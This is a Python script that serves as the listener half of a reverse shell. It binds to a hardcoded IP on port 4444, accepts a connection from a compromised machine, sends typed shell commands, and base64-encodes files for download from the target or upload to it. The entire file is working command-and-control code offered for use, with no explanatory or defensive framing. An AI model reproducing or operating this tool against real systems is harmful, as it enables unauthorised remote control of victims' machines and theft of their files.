import socket 
import json
import base64

def server(ip, port):
    global target

    lisetner = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    lisetner.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    lisetner.bind((ip, port))
    lisetner.listen(0)
    print('[+] Listening....')
    target, address = lisetner.accept()
    print(f"[+] Got connection from {address}")

def send(data):
    json_data = json.dumps(data)
    target.send(json_data.encode('utf-8'))

def recieve():
    json_data = '' 
    while True:
        try:
            json_data += target.recv(1024).decode('utf-8')
            return json.loads(json_data)
        except ValueError:
            continue

def run():
    while True:
        command = input('Shell#: ')
        send(command)
        if command == 'exit':
            break
        elif command[:2] == 'cd' and len(command) > 1:
            result = recieve()
            print(result)
        elif command [:8] == 'download':
            file_data = recieve()
            if file_data:  # Check if file data is not empty
                try:
                    with open(command[9:], 'wb') as f:
                        f.write(base64.b64decode(file_data))
                    print(f"[+] File {command[9:]} downloaded successfully")
                except Exception as e:
                    print(f"[-] Error saving file: {str(e)}")
            else:
                print(f"[-] File {command[9:]} not found on target")
        elif command[:6] == 'upload':
            try:
                with open(command[7:], 'rb') as f:
                    file_content = base64.b64encode(f.read()).decode('utf-8')
                    send(file_content)
                result = recieve()
                print(result)
            except FileNotFoundError:
                print(f"[-] File {command[7:]} not found")
                send("")  # Send empty data to prevent client from hanging
                result = recieve()
                print(result)
        else:
            result = recieve().encode('utf-8')
            print(result.decode('utf-8'))

server('172.20.162.85', 4444) 
run()